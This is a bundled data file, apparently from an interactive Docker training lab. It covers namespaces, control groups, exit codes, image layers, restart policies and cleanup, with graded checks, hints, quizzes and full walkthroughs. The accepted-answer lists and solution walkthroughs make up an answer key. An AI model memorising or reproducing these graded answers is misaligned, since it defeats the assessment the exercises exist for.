registry.harbourline.lab/tide-model:3"]},titleHtml:"Run <code>registry.harbourline.lab/tide-model:3</code> with at most 256 MB of memory, and call the container <code>tide</code>"},{id:"code",title:"`tide` did not finish. Which exit code does it have?",type:"answer_submitted",prompt:"Exit code",accept:["137"],see:{t:"Limits: control groups",id:"s-limits-control-groups"},near:[{k:"ans",v:"9",html:"That is the number of the signal. The exit code is 128 more."},{k:"ans",v:"0",html:"0 would be success. It never printed the word done."}],hints:["<code>docker ps -a</code> shows it in the column STATUS.","The signal that nobody can ignore is SIGKILL, with the number 9.","It is <strong>137</strong>: 128 + 9. <code>docker inspect -f &#39;{{.State.OOMKilled}}&#39; tide</code> says true."],learnHtml:"It stopped in the middle, without a message. The kernel has ended it, because the group was full. The exit code tells you so, if you know how to read it: 128 plus the number of the signal.",answer:{v:"137"},titleHtml:"<code>tide</code> did not finish. Which exit code does it have?"},{id:"diff",title:"Create the file `/tmp/note.txt` in `web`, and let docker show you what has changed in the container",type:"simulated_state",condition:"diff == web && inboxLike(web, /tmp/note.txt, /[\\s\\S]*/)",see:{t:"Files: layers",id:"s-files-layers"},near:[{k:"if",cond:"inboxLike(web, /tmp/note.txt, /[\\s\\S]*/)",html:"The file is there. Now ask: <code>docker diff web</code>."}],hints:["Two steps: run <code>touch</code> in the container, then ask docker for the difference.","<code>docker exec web touch /tmp/note.txt</code>, and then a command with the name diff.","<code>docker exec web touch /tmp/note.txt</code>, <code>docker diff web</code>. A means added, C means changed."],learnHtml:"The image is read only. What a container writes goes into its own thin layer on top. docker can show you this layer. (A real nginx container also lists some files of its own there, such as <code>/run/nginx.pid</code>.)",answer:{cmds:["docker exec web touch /tmp/note.txt","docker diff web"]},titleHtml:"Create the file <code>/tmp/note.txt</code> in <code>web</code>, and let docker show you what has changed in the container"},{id:"fresh",title:"Remove `web`, and start a new one with the same name from the same image. Is the note still there?",type:"simulated_state",condition:"rm-box == web && running(web) && !inboxLike(web, /tmp/note.txt, /[\\s\\S]*/)",see:{t:"Files: layers",id:"s-files-layers"},near:[{k:"if",cond:"restarted-box == web && !rm-box",html:"A restart keeps the container and its layer. Remove it, and make a new one."},{k:"if",cond:"rm-box == web && nobox(web)",html:"The old one is gone, and the note with it. Now start a new one."}],hints:["A running container needs <code>-f</code> to be removed.","The new one: <code>docker run -d --name web nginx:1.27-alpine</code>. Then look: <code>docker exec web ls /tmp</code>","<code>docker rm -f web</code>, <code>docker run -d --name web nginx:1.27-alpine</code>. The note is gone, because its layer is gone."],learnHtml:"Now the lesson that everybody learns once, some of them the hard way. Remove the container, and make a new one with the same name. Is your note still there?",answer:{cmds:["docker rm -f web","docker run -d --name web nginx:1.27-alpine"]},titleHtml:"Remove <code>web</code>, and start a new one with the same name from the same image. Is the note still there?"}],flags:[],quiz:[{id:"q1",prompt:"What do all containers on a computer share?",options:["The list of processes","The IP address","The kernel","The files"],correct:2,explanation:"There is only one kernel, the one of the host. That makes containers small and fast, and it is also why a hole in the kernel concerns all of them.",promptHtml:"What do all containers on a computer share?",optionsHtml:["The list of processes","The IP address","The kernel","The files"],explHtml:"There is only one kernel, the one of the host. That makes containers small and fast, and it is also why a hole in the kernel concerns all of them."},{id:"q2",prompt:"What does a namespace do?",options:["It limits how much memory a process gets","It gives each container a name that is easy to remember","It compresses the files of an image","It decides what a process can see"],correct:3,explanation:"Processes, network cards, mounted files, host name: each kind has its own namespace. How much a process may use is the job of control groups.",promptHtml:"What does a namespace do?",optionsHtml:["It limits how much memory a process gets","It gives each container a name that is easy to remember","It compresses the files of an image","It decides what a process can see"],explHtml:"Processes, network cards, mounted files, host name: each kind has its own namespace. How much a process may use is the job of control groups."},{id:"q3",prompt:"A container ended with code 137. What is the most likely reason?",options:["It was killed, often for using too much memory","The image was damaged during the download","The program was not found in the image","It finished its work without any problem at all"],correct:0,explanation:"137 is 128 plus 9, and signal 9 is SIGKILL. `docker inspect` shows OOMKilled: true if memory was the reason.",promptHtml:"A container ended with code 137. What is the most likely reason?",optionsHtml:["It was killed, often for using too much memory","The image was damaged during the download","The program was not found in the image","It finished its work without any problem at all"],explHtml:"137 is 128 plus 9, and signal 9 is SIGKILL. <code>docker inspect</code> shows OOMKilled: true if memory was the reason."},{id:"q4",prompt:"You change a file in a running container, and then remove the container. Where is the change?",options:["Gone","In the image","In the registry","In your home folder"],correct:0,explanation:"Changes go into a thin layer that belongs to this one container. The image stays as it was.",promptHtml:"You change a file in a running container, and then remove the container. Where is the change?",optionsHtml:["Gone","In the image","In the registry","In your home folder"],explHtml:"Changes go into a thin layer that belongs to this one container. The image stays as it was."},{id:"q5",prompt:"When is a virtual machine the better choice?",options:["When a hundred copies have to start in a second","When the image should be as small as possible","When the program needs a port of the host","When programs must be kept strictly apart"],correct:3,explanation:"A VM has its own kernel, so the wall is thicker. Many companies combine both: containers inside virtual machines.",promptHtml:"When is a virtual machine the better choice?",optionsHtml:["When a hundred copies have to start in a second","When the image should be as small as possible","When the program needs a port of the host","When programs must be kept strictly apart"],explHtml:"A VM has its own kernel, so the wall is thicker. Many companies combine both: containers inside virtual machines."}],groups:[{title:"The first containers",checks:["hello","over","system","kernel"]},{title:"Inside and outside",checks:["enter","outside","count","uts","pid","ip"]},{title:"Limits and layers",checks:["limit","code","diff","fresh"]}],walk:`<ol>
<li><code>docker run hello-world</code></li>
<li><code>docker ps -a</code>: Exited (0)</li>
<li><code>docker run --rm alpine:3.20 cat /etc/os-release</code>: 3.20.3</li>
<li><code>docker run --rm alpine:3.20 uname -r</code>: 6.8.0-49-generic, the same as on files01</li>
<li><code>docker run -it --name box alpine:3.20 sh</code>, then <code>ps</code>, then <code>exit</code></li>
<li><code>docker top web</code></li>
<li><code>sudo lsns -t pid</code>: 2 lines, the host and web</li>
<li><code>sudo unshare --uts bash</code>, <code>hostname box7</code>, <code>exit</code></li>
<li><code>sudo unshare --pid --fork --mount-proc bash</code>, <code>ps aux</code>, <code>exit</code></li>
<li><code>docker inspect web</code>: 172.17.0.2</li>
<li><code>docker run --name tide -m 256m registry.harbourline.lab/tide-model:3</code></li>
<li><code>docker ps -a</code>: 137</li>
<li><code>docker exec web touch /tmp/note.txt</code>, <code>docker diff web</code></li>
<li><code>docker rm -f web</code>, <code>docker run -d --name web nginx:1.27-alpine</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How a container differs from a virtual machine</li>
<li>What namespaces, control groups and layers do</li>
<li>How to look at a container from inside and from outside</li>
<li>Where changes go, and when they are lost</li>
</ul>
<h2 id="s-the-idea">The idea</h2>
<p>A program needs more than itself: libraries, settings, a certain version of Python. On the next computer, one of them is different, and nothing works. A <strong>container</strong> packs the program together with everything it needs, and starts it in its own small world.</p>
<p>But there is no second computer. A container is a <strong>normal process</strong> of the host with blinkers on. It sees only its own files, its own network and its own list of processes.</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Virtual machine</th>
<th>Container</th>
</tr>
</thead>
<tbody><tr>
<td>Contains</td>
<td>Virtual hardware, a kernel, a whole system</td>
<td>One program and its files</td>
</tr>
<tr>
<td>Kernel</td>
<td>Its own</td>
<td>The one of the host, shared</td>
</tr>
<tr>
<td>Start</td>
<td>Seconds to minutes</td>
<td>Less than a second</td>
</tr>
<tr>
<td>Size</td>
<td>Gigabytes</td>
<td>Megabytes</td>
</tr>
<tr>
<td>Wall</td>
<td>Thick: the hypervisor</td>
<td>Thinner: rules inside one kernel</td>
</tr>
<tr>
<td>Runs Windows programs on Linux</td>
<td>Yes</td>
<td>No</td>
</tr>
</tbody></table></div>
<p><strong>Docker</strong> is the best known tool for containers. An <strong>image</strong> is the packed template. A <strong>container</strong> is what runs from it. You can start many containers from one image.</p>
<blockquote>
<p>This module simulates Docker Engine 29 and Compose 5. The output was compared with the real programs. Older versions print some tables differently, for example <code>docker images</code>.</p>
</blockquote>
<h2 id="s-first-commands">First commands</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>docker run hello-world</code></td>
<td>Fetches the image if needed, makes a container, starts it</td>
</tr>
<tr>
<td><code>docker run --rm alpine:3.20 uname -r</code></td>
<td>Runs one command in a new container, then removes it</td>
</tr>
<tr>
<td><code>docker run -it --name box alpine:3.20 sh</code></td>
<td>A shell in a new container. <code>-i</code> connects the keyboard, <code>-t</code> gives it a terminal</td>
</tr>
<tr>
<td><code>docker ps</code>, <code>docker ps -a</code></td>
<td>Running containers, all containers</td>
</tr>
<tr>
<td><code>docker exec web ls /</code></td>
<td>One more command in a running container</td>
</tr>
<tr>
<td><code>docker rm -f web</code></td>
<td>Remove it, even if it runs</td>
</tr>
</tbody></table></div>
<p>A container lives as long as its first program. When <code>hello-world</code> has written its text, the container is finished, but it is still there, with the state Exited. The number behind it is the <strong>exit code</strong>: 0 means that all went well.</p>
<p><strong>Alpine</strong> is a very small Linux system, only a few megabytes, and popular for images.</p>
<h2 id="s-blinkers-namespaces">Blinkers: namespaces</h2>
<p>A <strong>namespace</strong> decides what a process can <strong>see</strong>. Linux has one kind for each part of the system.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Namespace</th>
<th>Own view of</th>
</tr>
</thead>
<tbody><tr>
<td>pid</td>
<td>Processes. The first one in the container has the number 1</td>
</tr>
<tr>
<td>net</td>
<td>Network cards, addresses, ports</td>
</tr>
<tr>
<td>mnt</td>
<td>Mounted files and folders</td>
</tr>
<tr>
<td>uts</td>
<td>The host name</td>
</tr>
<tr>
<td>ipc</td>
<td>Shared memory</td>
</tr>
<tr>
<td>user</td>
<td>User numbers</td>
</tr>
<tr>
<td>cgroup</td>
<td>Control groups</td>
</tr>
<tr>
<td>time</td>
<td>The clocks since the start of the computer. Docker does not use this one</td>
</tr>
</tbody></table></div>
<p>They are not a secret of Docker. Every process has them, and you find them as links in <code>/proc/PID/ns</code>.</p>
<pre><code>sudo lsns -t pid                                   all PID namespaces
sudo unshare --uts bash                            a shell with its own host name
sudo unshare --pid --fork --mount-proc bash        a shell with its own processes
sudo nsenter -t PID -n ip a                        look into the network of a container
</code></pre>
<p>So a process in a container has two numbers: 1 inside, and for example 4110 outside. <code>docker top web</code> shows the outside view. Root on the host can see and stop everything in all containers.</p>
<h2 id="s-limits-control-groups">Limits: control groups</h2>
<p>A <strong>control group</strong>, short cgroup, decides how much a process may <strong>use</strong>: memory, processor time, number of processes. Without limits, one container can take everything and slow down all others.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Option of <code>docker run</code></th>
<th>Limit</th>
</tr>
</thead>
<tbody><tr>
<td><code>-m 256m</code></td>
<td>Memory</td>
</tr>
<tr>
<td><code>--cpus 1.5</code></td>
<td>Processor time, one and a half cores</td>
</tr>
<tr>
<td><code>--pids-limit 100</code></td>
<td>Number of processes</td>
</tr>
</tbody></table></div>
<p>When a program wants more memory than its group has, the kernel ends it. That is the <strong>OOM killer</strong> (out of memory). The exit code is then 137: 128 plus the number of the signal, 9 for SIGKILL.</p>
<pre><code>docker inspect -f &#39;{{.State.ExitCode}} {{.State.OOMKilled}}&#39; tide
</code></pre>
<p><code>docker inspect</code> prints everything about a container. With <code>-f</code> you choose one value.</p>
<h2 id="s-files-layers">Files: layers</h2>
<p>An image consists of <strong>layers</strong>, one on top of the other. Each layer contains the files that one building step has added. Layers are never changed, and containers share them. When you start a container, it gets a thin new layer on top, only for itself.</p>
<pre><code>   writable layer of this container       your changes
   ---------------------------------
   nginx                                   read only
   Alpine Linux                            read only
</code></pre>
<p><code>docker diff web</code> shows what is in the writable layer: <code>A</code> added, <code>C</code> changed, <code>D</code> deleted. When you remove the container, this layer is deleted. That is wanted: a container is disposable. Data that must stay belongs in a <strong>volume</strong>, see lab 8.</p>
<p>The window <strong>Container Map</strong> draws containers, networks and layers.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.docker.com/learn/content/what-is-a-container/" target="_blank" rel="noopener noreferrer">What is a container? Docker documentation</a></li>
<li><a href="https://man7.org/linux/man-pages/man7/namespaces.7.html" target="_blank" rel="noopener noreferrer">namespaces(7), Linux manual</a></li>
<li><a href="https://man7.org/linux/man-pages/man7/cgroups.7.html" target="_blank" rel="noopener noreferrer">cgroups(7), Linux manual</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/190/final" target="_blank" rel="noopener noreferrer">NIST SP 800-190, Application Container Security Guide</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"chroot",title:"The grandfather",story:"The idea is older than most people who use it. In 1979, Unix version 7 got `chroot`, which shows a process only one part of the files. It was never meant as a prison: root can climb out. In 2000, FreeBSD added real jails, and Linux followed step by step.",clue:"Try the oldest tool of this kind: `sudo chroot /`.",when:"tried(/^(sudo +)?chroot\\b/)",link:["chroot","https://en.wikipedia.org/wiki/Chroot"],clueHtml:"Try the oldest tool of this kind: <code>sudo chroot /</code>."},{id:"mclean",title:"58 boxes on an old tanker",story:"In April 1956, the Ideal X left Newark with 58 metal boxes on deck. Loading loose cargo had cost 5.86 dollars per ton. With the boxes of Malcom McLean, a truck driver, it was about 16 cents. One size, any content: that is the idea that Docker borrowed.",clue:"Name a container after the first container ship: `ideal-x`.",when:"box(ideal-x)",link:["SS Ideal X","https://en.wikipedia.org/wiki/SS_Ideal_X"],clueHtml:"Name a container after the first container ship: <code>ideal-x</code>."},{id:"processcontainers",title:"They had to change the name",story:"Control groups were written at Google from 2006 on, and were first called process containers. The kernel developers found the word container too confusing, and renamed them in 2007. A few years later the whole world said container, and meant something else.",clue:"Look where the kernel keeps its groups: list the folder `/sys/fs/cgroup`.",when:"listed(/sys/fs/cgroup) || cwd(/sys/fs/cgroup)",link:["cgroups","https://en.wikipedia.org/wiki/Cgroups"],clueHtml:"Look where the kernel keeps its groups: list the folder <code>/sys/fs/cgroup</code>."}]},{schema_version:1,id:"05-running-containers",title:"The life of a container",summary:"Run a real service in the background, read its output, look inside, and find out why others have stopped.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["docker","logs","exec","exit codes","restart policy","limits"],objectives:["Run a service in the background and reach it","Read the logs of a container","Explain exit codes","Choose a restart policy and limits","Clean up safely"],standards:{nist:["SP 800-190"],cis:["Control 4"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["containers"],world:{admin:!0},apps:["terminal","boxview","editor","guide"],open:["terminal"],banner:!1,notify:{title:"The berth API moves in",body:"From ops: the program that knows which ship lies where is now a container image. Please start it on files01. By the way, there are some old containers around that nobody understands.",icon:"report"},docker:{images:["alpine:3.20"],run:['docker run --name nightly alpine:3.20 sh -c "backup-tool --all"','docker run --name import alpine:3.20 sh -c "echo reading the manifest; echo ERROR cannot open /data/manifest.csv >&2; exit 1"','docker run --name report alpine:3.20 echo "report written"',"docker run -d --name berths-new --restart always registry.harbourline.lab/berth-api:1.6"],ago:1,mayfail:!0}},checks:[{id:"start",title:"Run `registry.harbourline.lab/berth-api:1.4` in the background. Call it `berths`, and publish its port 8080 as port 8080 of files01",type:"simulated_state",condition:"running(berths) && boxLike(berths, HostConfig.PortBindings, /8080\\/tcp.*8080/)",see:{t:"Start a service",id:"s-start-a-service"},near:[{k:"if",cond:"box(berths) && !boxLike(berths, HostConfig.PortBindings, /8080/)",html:"It runs, but nobody can reach it, because no port is published. Remove it with <code>docker rm -f berths</code>, and start it with <code>-p 8080:8080</code>."},{k:"if",cond:"box(berths) && !running(berths)",html:"There is a container called berths, but it is not running. <code>docker logs berths</code> says why. Remove it before you try again."},{k:"cmd",re:"docker run .*berth-api:1\\.4 +-",fl:"",html:"Options have to stand before the image. After the image, they go to the program."}],hints:["You need <code>-d</code>, <code>--name</code> and <code>-p</code>, and all of them stand before the image.","<code>-p</code> takes two numbers: the port of files01, a colon, the port of the container.","<code>docker run -d --name berths -p 8080:8080 registry.harbourline.lab/berth-api:1.4</code>"],learnHtml:"A service should run in the background, have a name that you remember, and be reachable. Three options do that. The image comes from the company&#39;s own <strong>registry</strong>, a store for images, so its name begins with an address.",answer:{cmds:["docker run -d --name berths -p 8080:8080 registry.harbourline.lab/berth-api:1.4"]},titleHtml:"Run <code>registry.harbourline.lab/berth-api:1.4</code> in the background. Call it <code>berths</code>, and publish its port 8080 as port 8080 of files01"},{id:"ask",title:"Ask it from files01: `curl localhost:8080/berths`. Which ship lies at berth 2?",type:"answer_submitted",prompt:"Name of the ship",accept:["nordlys"],see:{t:"Start a service",id:"s-start-a-service"},near:[{k:"ans",v:"aurora",html:"Aurora lies at berth 4."}],hints:["Type the command from the task.","The answer is JSON. Each ship has a number for its berth.","At berth 2 lies <strong>Nordlys</strong>."],learnHtml:"The published port makes the container look like a service of files01. Test it the way a client would.",answer:{v:"nordlys"},titleHtml:"Ask it from files01: <code>curl localhost:8080/berths</code>. Which ship lies at berth 2?"},{id:"logs",title:"Read the logs of `berths`. Which variable is not set, so that it keeps everything in memory?",type:"answer_submitted",prompt:"Name of the variable",accept:["db_host"],see:{t:"Look at it",id:"s-look-at-it"},near:[],hints:["The command is <code>docker logs</code> with the name.","Look for the line with WARN.","The variable <strong>DB_HOST</strong> is not set, so there is no database. When the container is gone, new entries are gone, too."],learnHtml:"You do not see what a background container writes, but docker keeps it. The logs are always the first place to look, even when all seems well.",answer:{v:"db_host"},titleHtml:"Read the logs of <code>berths</code>. Which variable is not set, so that it keeps everything in memory?"},{id:"who",title:"Run `id` inside `berths`. Which user number does the program use?",type:"answer_submitted",prompt:"Number",accept:["10001"],see:{t:"Look at it",id:"s-look-at-it"},near:[{k:"ans",v:"0",html:"0 would be root. Did you ask inside the container?"},{k:"ans",v:"1000",html:"That is you on files01. Ask inside: <code>docker exec berths id</code>"}],hints:["<code>docker exec</code>, the name, the command.","<code>docker exec berths id</code>","The user is app, with the number <strong>10001</strong>."],learnHtml:"<code>docker exec</code> runs one more command inside a running container. A good image does not run its program as root. If somebody breaks in, they are only a small user.",answer:{v:"10001"},titleHtml:"Run <code>id</code> inside <code>berths</code>. Which user number does the program use?"},{id:"env",title:"The start page should greet with `Harbour West`. Replace the container by a new one with the variable `GREETING`",detail:"Same name, same port, same image.",type:"simulated_state",condition:"running(berths) && boxLike(berths, Config.Env, /GREETING=Harbour West/) && boxLike(berths, HostConfig.PortBindings, /8080/)",see:{t:"Replace, do not repair",id:"s-replace-do-not-repair"},near:[{k:"if",cond:'running(berths) && boxLike(berths, Config.Env, /GREETING=Harbour"/)',html:"Only the first word arrived. The shell cut at the space, so use quotes: <code>-e GREETING=&quot;Harbour West&quot;</code>."},{k:"if",cond:"nobox(berths)",html:"The old one is gone. Now start the new one, with name, port and variable."},{k:"cmd",re:"docker run .*--name berths",fl:"",html:"If the name is still taken, remove the old container first: <code>docker rm -f berths</code>."}],hints:["First remove the old one, or its name and its port are still taken.","The option is <code>-e</code>. The value has a space in it, so put quotes around it.","<code>docker rm -f berths</code>, then <code>docker run -d --name berths -p 8080:8080 -e GREETING=&quot;Harbour West&quot; registry.harbourline.lab/berth-api:1.4</code>"],learnHtml:"The variable GREETING changes the text on the start page. A variable cannot be changed in a container that exists. So you do what people do with containers: throw it away, and make a new one.",answer:{cmds:["docker rm -f berths",'docker run -d --name berths -p 8080:8080 -e GREETING="Harbour West" registry.harbourline.lab/berth-api:1.4']},titleHtml:"The start page should greet with <code>Harbour West</code>. Replace the container by a new one with the variable <code>GREETING</code>",detailHtml:"Same name, same port, same image."},{id:"missing",title:"Three stopped containers are left from yesterday. Which one did not find its program?",detail:"`docker ps -a` shows the exit codes.",type:"answer_submitted",prompt:"Name",accept:["nightly"],see:{t:"Exit codes",id:"s-exit-codes"},near:[{k:"ans",v:"import",html:"import has code 1. Its program started, and then reported an error."},{k:"ans",v:"report",html:"report has code 0. It finished without a problem."},{k:"ans",v:"berths-new",html:"That one is not stopped. It restarts all the time, and gets its own task."}],hints:["<code>docker ps -a</code>, column STATUS.","The code for &quot;not found&quot; is 127.","<strong>nightly</strong> has Exited (127). <code>docker logs nightly</code> says: backup-tool: not found."],learnHtml:"Containers that have ended stay in the list with their exit code. You do not have to guess, because some codes always mean the same.",answer:{v:"nightly"},titleHtml:"Three stopped containers are left from yesterday. Which one did not find its program?",detailHtml:"<code>docker ps -a</code> shows the exit codes."},{id:"why",title:"And why did `import` fail? Which file is missing?",type:"answer_submitted",prompt:"Path",accept:["/data/manifest.csv"],see:{t:"Exit codes",id:"s-exit-codes"},near:[],hints:["Read the logs of <code>import</code>.","<code>docker logs import</code>","It could not open <strong>/data/manifest.csv</strong>. Nobody gave the container that file. Lab 8 shows how to do it."],learnHtml:"Code 1 comes from the program itself. It means only that something went wrong. The reason is in the logs, which stay until the container is removed.",answer:{v:"/data/manifest.csv"},titleHtml:"And why did <code>import</code> fail? Which file is missing?"},{id:"loop",title:"`berths-new` starts and dies again and again. Read its last words, then remove it",type:"simulated_state",condition:"logs == berths-new && nobox(berths-new) || rm-box == berths-new && typed(/docker logs.*berths-new/)",see:{t:"Restart policies and limits",id:"s-restart-policies-and-limits"},near:[{k:"if",cond:"logs == berths-new && box(berths-new)",html:"You have read it: limits.json is missing. Now remove the container with force: <code>docker rm -f berths-new</code>."},{k:"if",cond:"nobox(berths-new)",html:"It is gone. Next time, read the logs first: they are deleted together with the container."}],hints:["Look at the status in <code>docker ps</code>, then at the logs.","It needs a file that is not in the image, so version 1.6 is broken. Remove the container. It may be running at this moment, so you need force.","<code>docker logs berths-new</code>, then <code>docker rm -f berths-new</code>"],learnHtml:"berths-new has the policy <code>always</code>. Its program crashes, docker starts it again, it crashes again. Each start costs time, and nothing gets better. Read the logs, then put an end to it.",answer:{cmds:["docker logs berths-new","docker rm -f berths-new"]},titleHtml:"<code>berths-new</code> starts and dies again and again. Read its last words, then remove it"},{id:"policy",title:"`berths` should come back after a crash or a reboot, unless somebody stops it on purpose. Set that without a new container",type:"simulated_state",condition:"boxis(berths, HostConfig.RestartPolicy.Name, unless-stopped)",see:{t:"Restart policies and limits",id:"s-restart-policies-and-limits"},near:[{k:"if",cond:"boxis(berths, HostConfig.RestartPolicy.Name, always)",html:"With <code>always</code>, it comes back after a reboot even if you had stopped it. The task asks for the other one."}],hints:["The command is <code>docker update</code>.","The policy with this meaning is called <code>unless-stopped</code>.","<code>docker update --restart unless-stopped berths</code>"],learnHtml:"Now berths. If the program crashes in the night, or files01 restarts, it should come back by itself. But if you stop it on purpose, it should stay down. The policy is one of the few settings that you can change in place.",answer:{cmds:["docker update --restart unless-stopped berths"]},titleHtml:"<code>berths</code> should come back after a crash or a reboot, unless somebody stops it on purpose. Set that without a new container"},{id:"memory",title:"Give `berths` a memory limit of 128 MB, also without a new container",detail:"docker wants a value for the swap as well. Give it the same number.",type:"simulated_state",condition:"running(berths) && boxis(berths, HostConfig.Memory, 134217728)",see:{t:"Restart policies and limits",id:"s-restart-policies-and-limits"},near:[{k:"cmd",re:"docker update (?!.*swap).*(-m|--memory)",fl:"",html:"Read the error. The swap limit has to be set at the same time: add <code>--memory-swap 128m</code>."}],hints:["It is the same command as before, with another option.","<code>--memory 128m</code>. The error message then asks for a second option, <code>--memory-swap</code>.","<code>docker update --memory 128m --memory-swap 128m berths</code>. <code>docker stats --no-stream</code> shows the limit."],learnHtml:"One hungry container can take the memory of all others. So every container should have a limit. berths needs about 15 MB, so 128 is plenty.",answer:{cmds:["docker update --memory 128m --memory-swap 128m berths"]},titleHtml:"Give <code>berths</code> a memory limit of 128 MB, also without a new container",detailHtml:"docker wants a value for the swap as well. Give it the same number."},{id:"stubborn",title:"Start `docker run -d --name sleeper alpine:3.20 sleep 600`, then stop it. Why does it take so long? Which exit code is left?",type:"answer_submitted",prompt:"Exit code",accept:["137"],see:{t:"Exit codes",id:"s-exit-codes"},near:[{k:"ans",v:"143",html:"That would be SIGTERM, 128 + 15. But sleep did not react to that one."},{k:"ans",v:"0",html:"It did not finish by itself. Look again with <code>docker ps -a</code>."}],hints:["Start it, stop it, and look at <code>docker ps -a</code>.","The code is 128 plus the number of the signal that ended it.","SIGKILL has the number 9, so it is <strong>137</strong>."],learnHtml:"<code>docker stop</code> asks politely with SIGTERM and waits 10 seconds. <code>sleep</code> as the first process does not listen, so docker has to use force. A good program closes its files when it is asked, and ends in a moment.",answer:{v:"137"},titleHtml:"Start <code>docker run -d --name sleeper alpine:3.20 sleep 600</code>, then stop it. Why does it take so long? Which exit code is left?"},{id:"tool",title:"Use a program without installing it: print the version of Python with the image `python:3.12-slim`, and leave no container behind",type:"simulated_state",condition:"typed(/^(sudo )?docker (container )?run .*--rm .*python:3\\.12-slim .*python3? (--version|-V)/)",see:{t:"Clean up",id:"s-clean-up"},near:[{k:"cmd",re:"docker run python",fl:"",html:"That works, but it leaves a stopped container behind. Add <code>--rm</code>."}],hints:["The option that removes the container at the end is <code>--rm</code>.","After the image comes the command: <code>python --version</code>.","<code>docker run --rm python:3.12-slim python --version</code>"],learnHtml:"Containers are also good for tools that you need only once. The image brings Python along, the container prints the version, and removes itself.",answer:{cmds:["docker run --rm python:3.12-slim python --version"]},titleHtml:"Use a program without installing it: print the version of Python with the image <code>python:3.12-slim</code>, and leave no container behind"},{id:"clean",title:"Clean up: remove all stopped containers at once. `berths` stays",type:"simulated_state",condition:"nobox(nightly) && nobox(import) && nobox(report) && running(berths)",see:{t:"Clean up",id:"s-clean-up"},near:[{k:"if",cond:"!running(berths)",html:"berths has to stay, and to run. Start it again: <code>docker start berths</code>."}],hints:["The command begins with <code>docker container</code>.","<code>docker container prune</code>, and confirm with y.","<code>docker container prune</code>. <code>docker rm nightly import report sleeper</code> does the same by name."],learnHtml:"Stopped containers take space and hide the ones that matter. You could remove them one by one, or all at once. <code>prune</code> never touches running containers.",answer:{cmds:["docker container prune"]},titleHtml:"Clean up: remove all stopped containers at once. <code>berths</code> stays"}],flags:[],quiz:[{id:"q1",prompt:"What does `-p 8080:80` mean?",options:["Port 8080 of the host leads to port 80 of the container","The container may use ports 80 to 8080","Port 80 of the host leads to port 8080 of the container","Two containers share a port"],correct:0,explanation:"Outside first, inside second. The same order is used for volumes: `-v outside:inside`.",promptHtml:"What does <code>-p 8080:80</code> mean?",optionsHtml:["Port 8080 of the host leads to port 80 of the container","The container may use ports 80 to 8080","Port 80 of the host leads to port 8080 of the container","Two containers share a port"],explHtml:"Outside first, inside second. The same order is used for volumes: <code>-v outside:inside</code>."},{id:"q2",prompt:"A container ended with code 127. What do you check first?",options:["Which network it is connected to","The name or path of the program","How much memory it may use","The free space on the disk of the host"],correct:1,explanation:"127 means that the program was not found, 126 that it could not be started. 125 means that docker itself had a problem.",promptHtml:"A container ended with code 127. What do you check first?",optionsHtml:["Which network it is connected to","The name or path of the program","How much memory it may use","The free space on the disk of the host"],explHtml:"127 means that the program was not found, 126 that it could not be started. 125 means that docker itself had a problem."},{id:"q3",prompt:"You want to change an environment variable of a running container. How?",options:["By editing a file inside the container","By replacing the container with a new one","With `docker update -e NAME=VALUE`","With `docker env`, while it runs"],correct:1,explanation:"Variables, ports and volumes are fixed when the container is made. That is why containers should be easy to replace.",promptHtml:"You want to change an environment variable of a running container. How?",optionsHtml:["By editing a file inside the container","By replacing the container with a new one","With <code>docker update -e NAME=VALUE</code>","With <code>docker env</code>, while it runs"],explHtml:"Variables, ports and volumes are fixed when the container is made. That is why containers should be easy to replace."},{id:"q4",prompt:"Which restart policy leaves a container alone after you have stopped it by hand, even after a reboot?",options:["no","always","unless-stopped","on-failure"],correct:2,explanation:"`always` starts it again when the Docker service restarts, for example after a reboot, even if you had stopped it.",promptHtml:"Which restart policy leaves a container alone after you have stopped it by hand, even after a reboot?",optionsHtml:["no","always","unless-stopped","on-failure"],explHtml:"<code>always</code> starts it again when the Docker service restarts, for example after a reboot, even if you had stopped it."},{id:"q5",prompt:"`docker logs web` shows nothing, although the program writes a log. What is the likely reason?",options:["The container has to be started with `--logs`","It writes into a file, not to its output","Docker keeps logs for one hour, and then deletes them","Only root can read the logs of a container"],correct:1,explanation:"`docker logs` shows what the first process writes to standard output and standard error. Good images send their logs there.",promptHtml:"<code>docker logs web</code> shows nothing, although the program writes a log. What is the likely reason?",optionsHtml:["The container has to be started with <code>--logs</code>","It writes into a file, not to its output","Docker keeps logs for one hour, and then deletes them","Only root can read the logs of a container"],explHtml:"<code>docker logs</code> shows what the first process writes to standard output and standard error. Good images send their logs there."}],groups:[{title:"Start a service",checks:["start","ask","logs","who","env"]},{title:"Why did they stop?",checks:["missing","why","loop"]},{title:"Make it solid",checks:["policy","memory","stubborn"]},{title:"Tools and rubbish",checks:["tool","clean"]}],walk:`<ol>
<li><code>docker run -d --name berths -p 8080:8080 registry.harbourline.lab/berth-api:1.4</code></li>
<li><code>curl localhost:8080/berths</code>: Nordlys</li>
<li><code>docker logs berths</code>: DB_HOST is not set</li>
<li><code>docker exec berths id</code>: 10001</li>
<li><code>docker rm -f berths</code>, then the first command again with <code>-e GREETING=&quot;Harbour West&quot;</code></li>
<li><code>docker ps -a</code>: nightly has Exited (127)</li>
<li><code>docker logs import</code>: /data/manifest.csv</li>
<li><code>docker logs berths-new</code>, <code>docker rm -f berths-new</code></li>
<li><code>docker update --restart unless-stopped berths</code></li>
<li><code>docker update --memory 128m --memory-swap 128m berths</code></li>
<li><code>docker stop sleeper</code>, <code>docker ps -a</code>: 137</li>
<li><code>docker run --rm python:3.12-slim python --version</code></li>
<li><code>docker container prune</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to run a service in the background and reach it</li>
<li>How to read what a container says, and look inside</li>
<li>What exit codes tell you</li>
<li>How to set restart policies and limits, and how to clean up</li>
</ul>
<h2 id="s-start-a-service">Start a service</h2>
<pre><code>docker run -d --name web -p 8080:80 nginx:1.27-alpine
</code></pre>
